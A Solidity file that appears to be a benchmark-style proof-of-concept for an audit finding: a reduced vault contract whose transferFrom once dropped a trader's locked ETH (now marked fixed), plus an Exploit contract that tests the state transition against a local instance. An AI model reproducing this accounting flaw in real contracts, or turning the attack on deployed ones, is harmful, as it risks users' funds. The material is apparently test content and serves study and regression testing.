// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// AuditVault 48700: Abacus transferFrom drops locked ether. Reduced local model preserves the reported state transition.

contract Vulnerable {
    // Model of the Vault's trader profile: a trader's positions and the ETH locked behind them (Trader.ethLocked).
    // seed() stands in for a purchase that locks 100; adjust() stands in for internalAdjustment, which charges ethLocked.
    mapping(address => uint256) public positions; mapping(address => uint256) public ethLockedOf;
    function seed(address who) external { positions[who] = 1; ethLockedOf[who] = 100; }
    function ethLocked() external view returns (uint256) { return ethLockedOf[msg.sender]; } // the caller's own locked ETH
    function transferFrom(address from, address to) external {
        positions[to] = positions[from]; positions[from] = 0;
        ethLockedOf[to] += ethLockedOf[from]; ethLockedOf[from] = 0; // FIX (Abacus commit 56e1ef8): the whole trader profile moves, locked ETH included
    }
    function adjust(uint256 cost) external { ethLockedOf[msg.sender] -= cost; }
}

contract Exploit {
    Vulnerable public bug;
    bool public success;

    constructor() {
        bug = new Vulnerable();
    }

    function attack() external {
        bug.seed(address(this)); bug.transferFrom(address(this), address(0xBEEF)); success = bug.positions(address(0xBEEF)) == 1 && bug.ethLocked() == 100;
    }
}


